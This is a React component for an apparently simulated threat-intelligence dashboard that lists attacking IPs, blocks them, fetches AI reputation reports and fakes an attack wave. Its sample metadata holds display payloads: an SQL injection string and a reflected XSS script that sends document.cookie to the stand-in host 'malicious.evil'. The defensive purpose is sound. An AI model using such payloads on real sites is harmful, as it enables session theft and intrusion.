import React, { useState, useEffect } from "react";
import { 
  ShieldAlert, 
  Search, 
  Filter, 
  Plus, 
  Trash2, 
  UserMinus, 
  UserPlus, 
  Globe, 
  Activity, 
  Cpu, 
  Brain, 
  Lock, 
  Unlock, 
  Sparkles, 
  Download, 
  RefreshCw, 
  Radio, 
  ArrowRight,
  AlertTriangle,
  Play,
  FileSpreadsheet,
  Terminal,
  HelpCircle
} from "lucide-react";
import { IPThreat, Alert } from "../types";

interface ExtendedThreat extends IPThreat {
  threatType: string;
  firstSeen: string;
  lastPayload?: string;
}

export default function TopThreatsView() {
  const [threats, setThreats] = useState<ExtendedThreat[]>([]);
  const [loading, setLoading] = useState(true);
  const [searchQuery, setSearchQuery] = useState("");
  const [riskFilter, setRiskFilter] = useState("All");
  const [statusFilter, setStatusFilter] = useState("All");
  const [sortBy, setSortBy] = useState<"requests" | "riskScore">("requests");
  
  // Custom Threat Form
  const [isFormOpen, setIsFormOpen] = useState(false);
  const [formIp, setFormIp] = useState("");
  const [formCountry, setFormCountry] = useState("United States");
  const [formHostname, setFormHostname] = useState("");
  const [formRiskScore, setFormRiskScore] = useState(85);
  const [formThreatType, setFormThreatType] = useState("DDoS / API Abuse");
  const [formRequests, setFormRequests] = useState(150);
  const [formPayload, setFormPayload] = useState("GET /api/v1/auth/login?user=admin'-- HTTP/1.1");

  // AI Analysis State
  const [selectedThreat, setSelectedThreat] = useState<ExtendedThreat | null>(null);
  const [analyzingIp, setAnalyzingIp] = useState<string | null>(null);
  const [aiReport, setAiReport] = useState<{
    reputation?: string;
    organization?: string;
    threatType?: string;
    summary?: string;
    mitigation?: string;
  } | null>(null);

  // Simulation Feedback
  const [waveRunning, setWaveRunning] = useState(false);
  const [simulationLogs, setSimulationLogs] = useState<string[]>([]);

  // Default initial threat details
  const threatMetadata: Record<string, { type: string; firstSeen: string; payload: string }> = {
    "185.234.216.34": {
      type: "SQL Injection Probe",
      firstSeen: "2 hours ago",
      payload: "SELECT * FROM users WHERE username = 'admin' AND password = '' OR '1'='1'"
    },
    "103.216.215.109": {
      type: "Credential Stuffing",
      firstSeen: "4 hours ago",
      payload: "POST /api/v1/auth/login {\"user\": \"root\", \"pass\": \"123456\"}"
    },
    "45.77.32.11": {
      type: "Reflected XSS",
      firstSeen: "5 hours ago",
      payload: "GET /search.php?q=<script>fetch('http://malicious.evil/log?c='+document.cookie)</script>"
    },
    "89.248.165.24": {
      type: "API Scans & Discovery",
      firstSeen: "1 day ago",
      payload: "GET /api/v2/config.json - User-Agent: Shodan-Scanner"
    },
    "192.168.1.101": {
      type: "Intranet Port Sweep",
      firstSeen: "3 days ago",
      payload: "TCP SYN Sweep - ports 1-1024"
    }
  };

  // Fetch threats from backend and enhance them with custom fields
  const fetchThreats = async () => {
    setLoading(true);
    try {
      const res = await fetch("/api/security/ip-threats");
      const data: IPThreat[] = await res.json();
      
      const enhanced: ExtendedThreat[] = data.map(item => {
        const meta = threatMetadata[item.ip] || {
          type: "Unidentified Probe",
          firstSeen: "Just now",
          payload: "GET /api/v1/status HTTP/1.1"
        };
        return {
          ...item,
          threatType: meta.type,
          firstSeen: meta.firstSeen,
          lastPayload: meta.payload
        };
      });
      setThreats(enhanced);
    } catch (err) {
      console.error("Error loading threats:", err);
    } finally {
      setLoading(false);
    }
  };

  useEffect(() => {
    fetchThreats();
  }, []);

  // Block/Unblock IP handler
  const handleToggleBlock = async (ip: string, currentBlocked: boolean) => {
    try {
      const res = await fetch("/api/security/block-ip", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ ip, block: !currentBlocked })
      });
      const data = await res.json();
      if (data.success) {
        setThreats(prev => prev.map(t => t.ip === ip ? { ...t, isBlocked: !currentBlocked } : t));
        if (selectedThreat && selectedThreat.ip === ip) {
          setSelectedThreat(prev => prev ? { ...prev, isBlocked: !currentBlocked } : null);
        }
        // Log block action in simulation console
        addSimLog(`System administrative gateway ${!currentBlocked ? "BLOCKED" : "UNBLOCKED"} inbound IP: ${ip}`);
      }
    } catch (err) {
      console.error("Error setting block policy:", err);
    }
  };

  // AI reputation report fetch
  const handleAnalyzeThreatAI = async (threat: ExtendedThreat) => {
    setAnalyzingIp(threat.ip);
    setAiReport(null);
    try {
      const res = await fetch("/api/security/ip-advisor", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ ip: threat.ip })
      });
      const data = await res.json();
      setAiReport(data);
    } catch (err) {
      console.error("AI report fetch failed:", err);
      setAiReport({
        reputation: "Suspicious",
        organization: "Dynamic Network Entity",
        threatType: threat.threatType,
        summary: "The AI agent was unable to connect to the external intelligence registry. Analysis has fell back to standard in-memory heuristics.",
        mitigation: `Execute 'sudo iptables -A INPUT -s ${threat.ip} -j DROP' to block packets.`
      });
    } finally {
      setAnalyzingIp(null);
    }
  };

  // Add custom simulated threat
  const handleAddThreat = (e: React.FormEvent) => {
    e.preventDefault();
    if (!formIp.trim()) return;

    const newThreat: ExtendedThreat = {
      ip: formIp.trim(),
      country: formCountry,
      hostname: formHostname.trim() || `simulated-node.${formIp.replace(/\./g, "-")}.net`,
      riskScore: formRiskScore,
      requests: formRequests,
      isBlocked: false,
      threatType: formThreatType,
      firstSeen: "Just now",
      lastPayload: formPayload
    };

    setThreats(prev => [newThreat, ...prev]);
    setIsFormOpen(false);
    addSimLog(`[SIMULATION REGISTRY] Injected new malicious threat node: ${newThreat.ip} (${newThreat.country})`);
    
    // Reset form fields
    setFormIp("");
    setFormHostname("");
    setFormRiskScore(85);
    setFormRequests(150);
    setFormPayload("GET /api/v1/auth/login?user=admin'-- HTTP/1.1");
  };

  // Trigger automated wave simulation
  const handleTriggerAttackWave = async () => {
    if (waveRunning) return;
    setWaveRunning(true);
    setSimulationLogs([]);
    addSimLog("Initializing threat stress-test wave simulation...");

    const attackScenarios = [
      { ip: "185.234.216.34", country: "Russia", desc: "SQL injection payload wave on customer portal" },
      { ip: "103.216.215.109", country: "China", desc: "Brute force admin password stuffing attack" },
      { ip: "45.77.32.11", country: "United States", desc: "Reflected XSS script upload attempts" }
    ];

    for (let i = 0; i < attackScenarios.length; i++) {
      const scenario = attackScenarios[i];
      await new Promise(resolve => setTimeout(resolve, 800));
      addSimLog(`[ATTACK WAVE] ${scenario.ip} sending packet bursts: ${scenario.desc}`);
      
      try {
        await fetch("/api/security/simulate-login", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ ip: scenario.ip, country: scenario.country })
        });
      } catch (err) {}
    }

    await new Promise(resolve => setTimeout(resolve, 600));
    addSimLog("Threat wave completed. WAF logs recorded the event alerts. Gateways held securely.");
    setWaveRunning(false);
  };

  const addSimLog = (msg: string) => {
    const timestamp = new Date().toLocaleTimeString();
    setSimulationLogs(prev => [`[${timestamp}] ${msg}`, ...prev.slice(0, 30)]);
  };

  // CSV Report Generator
  const handleExportCSV = () => {
    const headers = ["IP Address", "Country", "Hostname", "Risk Score", "Threat Type", "Requests Count", "Status", "First Seen"];
    const rows = filteredThreats.map(t => [
      t.ip,
      t.country,
      t.hostname,
      t.riskScore,
      t.threatType,
      t.requests,
      t.isBlocked ? "Blocked" : "Active / Monitored",
      t.firstSeen
    ]);

    const csvContent = "data:text/csv;charset=utf-8," 
      + [headers.join(","), ...rows.map(e => e.map(val => `"${val}"`).join(","))].join("\n");
    
    const encodedUri = encodeURI(csvContent);
    const link = document.createElement("a");
    link.setAttribute("href", encodedUri);
    link.setAttribute("download", `Threat_Intelligence_Brief_${Date.now()}.csv`);
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
  };

  // Compute severity and color utilities
  const getRiskDetails = (score: number) => {
    if (score >= 80) return { label: "Critical", color: "text-red-400 border-red-500/30 bg-red-500/10" };
    if (score >= 60) return { label: "High", color: "text-orange-400 border-orange-500/30 bg-orange-500/10" };
    if (score >= 40) return { label: "Medium", color: "text-amber-400 border-amber-500/30 bg-amber-500/10" };
    return { label: "Low", color: "text-emerald-400 border-emerald-500/30 bg-emerald-500/10" };
  };

  // Sorting & Filtering logic
  const filteredThreats = threats.filter(t => {
    const matchesSearch = t.ip.toLowerCase().includes(searchQuery.toLowerCase()) || 
                          t.hostname.toLowerCase().includes(searchQuery.toLowerCase()) || 
                          t.country.toLowerCase().includes(searchQuery.toLowerCase()) ||
                          t.threatType.toLowerCase().includes(searchQuery.toLowerCase());
    
    let matchesRisk = true;
    if (riskFilter === "Critical") matchesRisk = t.riskScore >= 80;
    else if (riskFilter === "High") matchesRisk = t.riskScore >= 60 && t.riskScore < 80;
    else if (riskFilter === "Medium") matchesRisk = t.riskScore >= 40 && t.riskScore < 60;
    else if (riskFilter === "Low") matchesRisk = t.riskScore < 40;

    let matchesStatus = true;
    if (statusFilter === "Blocked") matchesStatus = t.isBlocked;
    else if (statusFilter === "Active") matchesStatus = !t.isBlocked;

    return matchesSearch && matchesRisk && matchesStatus;
  }).sort((a, b) => {
    if (sortBy === "riskScore") return b.riskScore - a.riskScore;
    return b.requests - a.requests;
  });

  // Calculate high-level summary metrics
  const totalThreats = threats.length;
  const criticalThreats = threats.filter(t => t.riskScore >= 80).length;
  const blockedThreats = threats.filter(t => t.isBlocked).length;
  const peakThreatIp = threats.length > 0 ? threats.sort((a, b) => b.requests - a.requests)[0].ip : "None";

  return (
    <div className="space-y-6 animate-in fade-in duration-300" id="top-threats-dashboard">
      
      {/* Visual Section Header */}
      <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg relative overflow-hidden">
        <div className="absolute top-0 right-0 w-36 h-36 bg-red-500/5 rounded-full blur-3xl pointer-events-none"></div>
        <div className="space-y-1 relative z-10">
          <div className="flex items-center gap-2 text-red-400">
            <ShieldAlert className="w-5 h-5 animate-pulse text-red-500" />
            <span className="text-xs font-mono font-bold uppercase tracking-wider text-red-500">Threat Intel Registry</span>
          </div>
          <h2 className="text-lg font-display font-bold text-gray-100">Top Attack Threats & Vectors</h2>
          <p className="text-xs text-gray-500">
            Real-time malicious traffic sources, IP threat intelligence indicators, automated firewall blocks, and AI exploit analyses.
          </p>
        </div>

        <div className="flex flex-wrap items-center gap-2.5 z-10">
          <button
            onClick={handleTriggerAttackWave}
            disabled={waveRunning}
            className={`flex items-center gap-1.5 px-3 py-2 rounded-lg border text-xs font-mono font-bold transition duration-200 cursor-pointer ${
              waveRunning
                ? "bg-red-500/20 border-red-500/40 text-red-400 animate-pulse"
                : "bg-red-500/10 border-red-500/20 hover:border-red-500/50 text-red-400 hover:bg-red-500 hover:text-white"
            }`}
          >
            <Play className={`w-3.5 h-3.5 ${waveRunning ? "animate-spin" : ""}`} />
            <span>{waveRunning ? "SIMULATING WAVE..." : "TRIGGER ATTACK WAVE"}</span>
          </button>

          <button
            onClick={() => setIsFormOpen(!isFormOpen)}
            className="flex items-center gap-1.5 px-3 py-2 rounded-lg border border-cyber-border bg-cyber-dark hover:bg-cyber-border/40 text-gray-300 hover:text-white text-xs font-mono transition duration-200 cursor-pointer"
          >
            <Plus className="w-3.5 h-3.5 text-cyan-400" />
            <span>SIMULATE NEW THREAT</span>
          </button>

          <button
            onClick={handleExportCSV}
            className="flex items-center gap-1.5 px-3 py-2 rounded-lg border border-cyber-border bg-cyber-dark hover:bg-cyber-border/40 text-gray-300 hover:text-white text-xs font-mono transition duration-200 cursor-pointer"
            title="Export CSV Brief"
          >
            <Download className="w-3.5 h-3.5 text-purple-400" />
            <span className="hidden sm:inline">EXPORT BRIEF</span>
          </button>
        </div>
      </div>

      {/* Grid: Indicators */}
      <div className="grid grid-cols-2 lg:grid-cols-4 gap-4">
        
        {/* Total Registered Threats */}
        <div className="bg-cyber-card border border-cyber-border p-4 rounded-xl flex items-center justify-between relative overflow-hidden">
          <div className="space-y-1">
            <span className="text-[10px] text-gray-500 uppercase tracking-wider font-mono">Monitored Vectors</span>
            <div className="flex items-baseline gap-1">
              <span className="text-2xl font-bold font-display text-gray-100">{totalThreats}</span>
              <span className="text-[10px] text-gray-500 font-mono">actors</span>
            </div>
            <div className="text-[9px] font-mono text-gray-400">
              Active threat entities registered
            </div>
          </div>
          <div className="w-10 h-10 rounded-lg bg-cyber-border/40 border border-cyber-border flex items-center justify-center text-gray-400">
            <Globe className="w-5 h-5 text-gray-400" />
          </div>
        </div>

        {/* Critical Risk Threats */}
        <div className="bg-cyber-card border border-cyber-border p-4 rounded-xl flex items-center justify-between relative overflow-hidden">
          <div className="space-y-1">
            <span className="text-[10px] text-gray-500 uppercase tracking-wider font-mono">Critical Threats</span>
            <div className="flex items-baseline gap-1">
              <span className="text-2xl font-bold font-display text-red-500">{criticalThreats}</span>
              <span className="text-[10px] text-gray-500 font-mono">critical</span>
            </div>
            <div className="text-[9px] font-mono text-red-500/80 font-semibold">
              Risk score ≥ 80 requires action
            </div>
          </div>
          <div className="w-10 h-10 rounded-lg bg-red-500/10 border border-red-500/20 flex items-center justify-center text-red-500">
            <ShieldAlert className="w-5 h-5 animate-pulse" />
          </div>
        </div>

        {/* Mitigated Threats */}
        <div className="bg-cyber-card border border-cyber-border p-4 rounded-xl flex items-center justify-between relative overflow-hidden">
          <div className="space-y-1">
            <span className="text-[10px] text-gray-500 uppercase tracking-wider font-mono">Mitigated / Blocked</span>
            <div className="flex items-baseline gap-1">
              <span className="text-2xl font-bold font-display text-emerald-400">{blockedThreats}</span>
              <span className="text-[10px] text-gray-500 font-mono">IPs</span>
            </div>
            <div className="text-[9px] font-mono text-emerald-400/80">
              Blocked at API gateway level
            </div>
          </div>
          <div className="w-10 h-10 rounded-lg bg-emerald-500/10 border border-emerald-500/20 flex items-center justify-center text-emerald-400">
            <Lock className="w-5 h-5" />
          </div>
        </div>

        {/* Peak Threat IP */}
        <div className="bg-cyber-card border border-cyber-border p-4 rounded-xl flex items-center justify-between relative overflow-hidden">
          <div className="space-y-1">
            <span className="text-[10px] text-gray-500 uppercase tracking-wider font-mono">Peak Attack Node</span>
            <div className="flex items-baseline gap-1">
              <span className="text-md font-bold font-mono text-cyan-400 truncate max-w-[140px] block" title={peakThreatIp}>
                {peakThreatIp}
              </span>
            </div>
            <div className="text-[9px] font-mono text-gray-500">
              Highest total packet requests
            </div>
          </div>
          <div className="w-10 h-10 rounded-lg bg-cyan-500/10 border border-cyan-500/20 flex items-center justify-center text-cyan-400">
            <Activity className="w-5 h-5" />
          </div>
        </div>

      </div>

      {/* Collapsible custom threat simulated input */}
      {isFormOpen && (
        <div className="bg-cyber-card border border-red-500/20 rounded-xl p-5 shadow-lg space-y-4 animate-in slide-in-from-top duration-200">
          <div className="flex items-center justify-between border-b border-cyber-border/40 pb-3">
            <h4 className="text-xs font-mono font-bold uppercase text-red-400 tracking-wider flex items-center gap-1.5">
              <Cpu className="w-4 h-4 text-red-500" />
              <span>Simulate Threat Node Constructor</span>
            </h4>
            <button 
              onClick={() => setIsFormOpen(false)}
              className="text-gray-400 hover:text-white font-mono text-xs cursor-pointer"
            >
              CLOSE
            </button>
          </div>

          <form onSubmit={handleAddThreat} className="grid grid-cols-1 md:grid-cols-3 gap-4">
            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">IP Address</label>
              <input 
                type="text" 
                placeholder="e.g. 195.14.28.115"
                value={formIp}
                onChange={(e) => setFormIp(e.target.value)}
                required
                className="w-full bg-cyber-dark border border-cyber-border rounded-lg px-3 py-2 text-xs text-gray-300 font-mono focus:outline-none focus:border-red-500/50"
              />
            </div>

            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Country</label>
              <select 
                value={formCountry}
                onChange={(e) => setFormCountry(e.target.value)}
                className="w-full bg-cyber-dark border border-cyber-border rounded-lg px-3 py-2 text-xs font-mono text-gray-300 focus:outline-none focus:border-red-500/50 cursor-pointer"
              >
                <option value="Russia">Russia</option>
                <option value="China">China</option>
                <option value="North Korea">North Korea</option>
                <option value="Iran">Iran</option>
                <option value="United States">United States</option>
                <option value="Netherlands">Netherlands</option>
                <option value="Germany">Germany</option>
                <option value="Brazil">Brazil</option>
              </select>
            </div>

            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Hostname</label>
              <input 
                type="text" 
                placeholder="e.g. rogue-proxy.ru"
                value={formHostname}
                onChange={(e) => setFormHostname(e.target.value)}
                className="w-full bg-cyber-dark border border-cyber-border rounded-lg px-3 py-2 text-xs text-gray-300 font-mono focus:outline-none focus:border-red-500/50"
              />
            </div>

            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Threat Category</label>
              <select 
                value={formThreatType}
                onChange={(e) => setFormThreatType(e.target.value)}
                className="w-full bg-cyber-dark border border-cyber-border rounded-lg px-3 py-2 text-xs font-mono text-gray-300 focus:outline-none focus:border-red-500/50 cursor-pointer"
              >
                <option value="SQL Injection Probe">SQL Injection Probe</option>
                <option value="Credential Stuffing">Credential Stuffing</option>
                <option value="Reflected XSS">Reflected XSS</option>
                <option value="API Scans & Discovery">API Scans & Discovery</option>
                <option value="DDoS / API Abuse">DDoS / API Abuse</option>
                <option value="Remote Code Execution Attempt">Remote Code Execution Attempt</option>
              </select>
            </div>

            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Risk Score (0 - 100)</label>
              <div className="flex items-center gap-2">
                <input 
                  type="range" 
                  min="10" 
                  max="100" 
                  value={formRiskScore}
                  onChange={(e) => setFormRiskScore(parseInt(e.target.value))}
                  className="flex-1 h-1.5 bg-cyber-dark border border-cyber-border rounded-lg appearance-none cursor-pointer accent-red-500"
                />
                <span className="text-xs font-mono font-bold text-red-400 w-8 text-right">{formRiskScore}</span>
              </div>
            </div>

            <div className="space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Simulated Requests</label>
              <input 
                type="number" 
                min="1" 
                max="10000"
                value={formRequests}
                onChange={(e) => setFormRequests(parseInt(e.target.value) || 0)}
                className="w-full bg-cyber-dark border border-cyber-border rounded-lg px-3 py-2 text-xs text-gray-300 font-mono focus:outline-none focus:border-red-500/50"
              />
            </div>

            <div className="md:col-span-3 space-y-1.5">
              <label className="text-[10px] font-mono uppercase tracking-wider text-gray-400 block">Simulated Exploit Payload Signature</label>
              <input 
                type="text" 
                value={formPayload}
                onChange={(e) => setFormPayload(e.target.value)}
                className="w-full bg-[#05070f] border border-cyber-border rounded-lg px-3 py-2 text-xs text-red-400 font-mono focus:outline-none focus:border-red-500/50"
              />
            </div>

            <div className="md:col-span-3 flex justify-end">
              <button 
                type="submit" 
                className="bg-red-500 hover:bg-red-600 text-white font-mono font-bold text-xs px-5 py-2 rounded-lg shadow-lg transition duration-200 cursor-pointer"
              >
                DEPLOY SIMULATED TARGET
              </button>
            </div>
          </form>
        </div>
      )}

      {/* Interactive table & controls */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-6">
        
        {/* Main Threat Matrix list */}
        <div className="xl:col-span-8 bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg flex flex-col justify-between">
          <div className="space-y-4">
            
            {/* Filter controls */}
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 border-b border-cyber-border/40 pb-4">
              <div className="relative flex-1">
                <Search className="absolute left-2.5 top-2.5 w-4 h-4 text-gray-500" />
                <input 
                  type="text" 
                  placeholder="Search threat IPs, hostnames, countries..." 
                  value={searchQuery}
                  onChange={(e) => setSearchQuery(e.target.value)}
                  className="bg-cyber-dark border border-cyber-border rounded-lg pl-9 pr-3 py-2 text-xs text-gray-300 font-mono focus:outline-none focus:border-cyan-400/80 w-full"
                />
              </div>

              <div className="flex flex-wrap items-center gap-2.5">
                {/* Risk Filter */}
                <div className="flex items-center gap-1.5">
                  <Filter className="w-3.5 h-3.5 text-gray-500" />
                  <select 
                    value={riskFilter}
                    onChange={(e) => setRiskFilter(e.target.value)}
                    className="bg-cyber-dark border border-cyber-border rounded-lg px-2.5 py-1.5 text-xs font-mono text-gray-300 focus:outline-none focus:border-cyan-400 cursor-pointer"
                  >
                    <option value="All">All Risk Levels</option>
                    <option value="Critical">Critical (≥80)</option>
                    <option value="High">High (60-79)</option>
                    <option value="Medium">Medium (40-59)</option>
                    <option value="Low">Low (&lt;40)</option>
                  </select>
                </div>

                {/* Status Filter */}
                <select 
                  value={statusFilter}
                  onChange={(e) => setStatusFilter(e.target.value)}
                  className="bg-cyber-dark border border-cyber-border rounded-lg px-2.5 py-1.5 text-xs font-mono text-gray-300 focus:outline-none focus:border-cyan-400 cursor-pointer"
                >
                  <option value="All">All Gateways</option>
                  <option value="Blocked">Blocked Only</option>
                  <option value="Active">Monitored / Active Only</option>
                </select>

                {/* Sorting */}
                <select 
                  value={sortBy}
                  onChange={(e) => setSortBy(e.target.value as any)}
                  className="bg-cyber-dark border border-cyber-border rounded-lg px-2.5 py-1.5 text-xs font-mono text-gray-300 focus:outline-none focus:border-cyan-400 cursor-pointer"
                >
                  <option value="requests">Sort by Volume</option>
                  <option value="riskScore">Sort by Risk Score</option>
                </select>
              </div>
            </div>

            {/* Table */}
            <div className="overflow-x-auto">
              <table className="w-full text-left font-mono text-xs">
                <thead>
                  <tr className="border-b border-cyber-border/40 text-gray-500 uppercase text-[10px] pb-2">
                    <th className="py-2.5 pl-1">Threat IP / Hostname</th>
                    <th className="py-2.5">Origin Location</th>
                    <th className="py-2.5">Category Type</th>
                    <th className="py-2.5">Risk Rating</th>
                    <th className="py-2.5 text-right">Bursts Count</th>
                    <th className="py-2.5 text-right pr-1">Firewall Rule</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-cyber-border/20 text-gray-300">
                  {loading ? (
                    <tr>
                      <td colSpan={6} className="text-center py-10 text-gray-500 italic">
                        <RefreshCw className="w-5 h-5 animate-spin mx-auto text-brand-blue mb-2" />
                        Synchronizing active threat sensors...
                      </td>
                    </tr>
                  ) : filteredThreats.length === 0 ? (
                    <tr>
                      <td colSpan={6} className="text-center py-10 text-gray-500 italic">
                        No high-priority threats matching current filters.
                      </td>
                    </tr>
                  ) : (
                    filteredThreats.map((threat) => {
                      const risk = getRiskDetails(threat.riskScore);
                      const isCurrentlySelected = selectedThreat?.ip === threat.ip;
                      return (
                        <tr 
                          key={threat.ip} 
                          onClick={() => {
                            setSelectedThreat(threat);
                            setAiReport(null);
                          }}
                          className={`hover:bg-cyber-dark/40 transition cursor-pointer ${
                            isCurrentlySelected ? "bg-cyber-border/40 border-l-2 border-brand-blue" : ""
                          }`}
                        >
                          <td className="py-3 pl-1.5">
                            <div className="font-bold text-gray-200">{threat.ip}</div>
                            <div className="text-[10px] text-gray-500 truncate max-w-[150px]">{threat.hostname}</div>
                          </td>
                          <td className="py-3">
                            <div className="flex items-center gap-1.5 text-gray-300">
                              <span className="text-[10px] text-gray-400">{threat.country}</span>
                            </div>
                          </td>
                          <td className="py-3 text-gray-300 font-sans text-[11px]">
                            {threat.threatType}
                          </td>
                          <td className="py-3">
                            <span className={`px-2 py-0.5 rounded text-[9px] font-bold border ${risk.color}`}>
                              {threat.riskScore} - {risk.label}
                            </span>
                          </td>
                          <td className="py-3 text-right text-gray-200 font-bold">
                            {threat.requests.toLocaleString()}
                          </td>
                          <td className="py-3 text-right pr-1.5" onClick={(e) => e.stopPropagation()}>
                            <button
                              onClick={() => handleToggleBlock(threat.ip, threat.isBlocked)}
                              className={`px-2.5 py-1 rounded text-[10px] font-mono font-bold transition duration-200 cursor-pointer ${
                                threat.isBlocked 
                                  ? "bg-emerald-500/10 hover:bg-emerald-500 hover:text-white border border-emerald-500/20 text-emerald-400" 
                                  : "bg-red-500/10 hover:bg-red-500 hover:text-white border border-red-500/20 text-red-400"
                              }`}
                            >
                              {threat.isBlocked ? "UNBAN" : "BAN"}
                            </button>
                          </td>
                        </tr>
                      );
                    })
                  )}
                </tbody>
              </table>
            </div>

          </div>

          <div className="flex items-center justify-between text-[10px] font-mono text-gray-500 pt-3 border-t border-cyber-border/40 mt-4">
            <span>Grid Displaying {filteredThreats.length} threat vectors</span>
            <span>Refreshes dynamically with active attacks</span>
          </div>
        </div>

        {/* Dynamic side panel details & AI Intel Advisor */}
        <div className="xl:col-span-4 space-y-6">
          
          {/* Active threat details and AI briefing */}
          <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg space-y-4">
            <div className="flex items-center justify-between border-b border-cyber-border/40 pb-3">
              <h4 className="text-xs font-mono font-bold uppercase text-gray-200 tracking-wider flex items-center gap-1.5">
                <Brain className="w-4 h-4 text-cyan-400" />
                <span>AI Threat Intel Advisor</span>
              </h4>
              <span className="text-[9px] font-mono text-gray-500">Live AI Sandboxing</span>
            </div>

            {selectedThreat ? (
              <div className="space-y-4">
                
                {/* Threat general summary header */}
                <div className="p-3 bg-cyber-dark/60 border border-cyber-border rounded-lg space-y-2">
                  <div className="flex items-center justify-between">
                    <span className="text-[10px] font-mono font-bold text-gray-400">{selectedThreat.ip}</span>
                    <span className={`px-1.5 py-0.5 rounded text-[8px] font-bold uppercase ${
                      selectedThreat.isBlocked ? "bg-emerald-500/15 text-emerald-400" : "bg-red-500/15 text-red-400"
                    }`}>
                      {selectedThreat.isBlocked ? "Blocked" : "Active Probe"}
                    </span>
                  </div>
                  
                  <div className="grid grid-cols-2 gap-2 text-[10px]">
                    <div>
                      <span className="text-gray-500">Origin:</span>
                      <div className="text-gray-300 font-semibold">{selectedThreat.country}</div>
                    </div>
                    <div>
                      <span className="text-gray-500">Seen:</span>
                      <div className="text-gray-300 font-semibold">{selectedThreat.firstSeen}</div>
                    </div>
                  </div>
                </div>

                {/* Exploit details */}
                <div className="space-y-1">
                  <div className="text-[10px] font-mono uppercase tracking-wider text-gray-500">Latest Packet Payload:</div>
                  <div className="bg-cyber-dark text-red-400 font-mono text-[10px] p-2.5 rounded border border-cyber-border max-h-24 overflow-y-auto whitespace-pre-wrap break-all">
                    {selectedThreat.lastPayload || "No payload logged."}
                  </div>
                </div>

                {/* Analyze with AI Button */}
                <button
                  onClick={() => handleAnalyzeThreatAI(selectedThreat)}
                  disabled={analyzingIp === selectedThreat.ip}
                  className="w-full bg-cyan-400 hover:bg-cyan-500 disabled:bg-gray-700 text-black font-mono font-bold text-xs py-2 rounded-lg flex items-center justify-center gap-1.5 transition cursor-pointer"
                >
                  <Sparkles className="w-3.5 h-3.5" />
                  <span>{analyzingIp === selectedThreat.ip ? "INTELLIGENCE RETRIEVAL..." : "RUN AI INTEL LOOKUP"}</span>
                </button>

                {/* AI advisor response details */}
                {aiReport && (
                  <div className="space-y-3 pt-3 border-t border-cyber-border/40 animate-in fade-in duration-300">
                    
                    <div className="flex items-center justify-between text-[10px] font-mono">
                      <span className="text-gray-400">Threat Reputation:</span>
                      <span className={`font-bold ${
                        aiReport.reputation === "Malicious" ? "text-red-400" : "text-amber-400"
                      }`}>{aiReport.reputation}</span>
                    </div>

                    <div className="space-y-1">
                      <div className="text-[10px] font-mono text-gray-500 uppercase">Estimated Organization / ISP:</div>
                      <div className="text-[11px] font-sans text-gray-200 font-medium">{aiReport.organization}</div>
                    </div>

                    <div className="space-y-1">
                      <div className="text-[10px] font-mono text-gray-500 uppercase">Threat Vector Classification:</div>
                      <div className="text-[11px] font-sans text-cyan-400 font-semibold">{aiReport.threatType}</div>
                    </div>

                    <div className="space-y-1">
                      <div className="text-[10px] font-mono text-gray-500 uppercase">Summary Analysis:</div>
                      <p className="text-[11px] text-gray-400 leading-relaxed font-sans">{aiReport.summary}</p>
                    </div>

                    <div className="space-y-1 pt-1.5">
                      <div className="text-[10px] font-mono text-gray-500 uppercase flex items-center gap-1">
                        <Terminal className="w-3 h-3 text-cyan-400" />
                        <span>Recommended Firewall Block command:</span>
                      </div>
                      <div className="bg-[#05070f] text-gray-300 font-mono text-[9px] p-2 rounded border border-cyber-border select-all">
                        {aiReport.mitigation}
                      </div>
                    </div>

                  </div>
                )}

              </div>
            ) : (
              <div className="text-center py-12 border border-dashed border-cyber-border rounded-xl space-y-2 text-gray-500">
                <ShieldAlert className="w-8 h-8 mx-auto text-gray-600 animate-pulse" />
                <p className="text-xs font-mono">No threat actor selected.</p>
                <p className="text-[10px] text-gray-600 max-w-xs mx-auto">Click on any row in the threat registry matrix to run deep vulnerability signatures and launch AI reputation advisors.</p>
              </div>
            )}
          </div>

          {/* Simulation activity logger console */}
          <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 shadow-lg space-y-3.5">
            <div className="flex items-center justify-between border-b border-cyber-border/40 pb-3">
              <div className="flex items-center gap-2">
                <Terminal className="w-4 h-4 text-cyan-400" />
                <h4 className="text-xs font-mono font-bold uppercase text-gray-200 tracking-wider">Gateway Sandbox Console</h4>
              </div>
              <span className="flex h-1.5 w-1.5 relative">
                <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-red-400 opacity-75"></span>
                <span className="relative inline-flex rounded-full h-1.5 w-1.5 bg-red-400"></span>
              </span>
            </div>

            <div className="bg-[#05070f] border border-cyber-border rounded-lg p-3.5 font-mono text-[10px] text-gray-400 space-y-1.5 h-44 overflow-y-auto">
              {simulationLogs.length === 0 ? (
                <div className="h-full flex items-center justify-center text-gray-600 italic text-center leading-relaxed">
                  Sandbox active. Trace commands will register here upon blocking actors or triggering attack waves.
                </div>
              ) : (
                simulationLogs.map((log, idx) => (
                  <div key={idx} className="leading-relaxed border-b border-cyber-border/10 pb-1">
                    <span className="text-cyan-400 font-bold shrink-0">&gt;&gt;</span> <span className="text-gray-300">{log}</span>
                  </div>
                ))
              )}
            </div>
          </div>

        </div>

      </div>

    </div>
  );
}
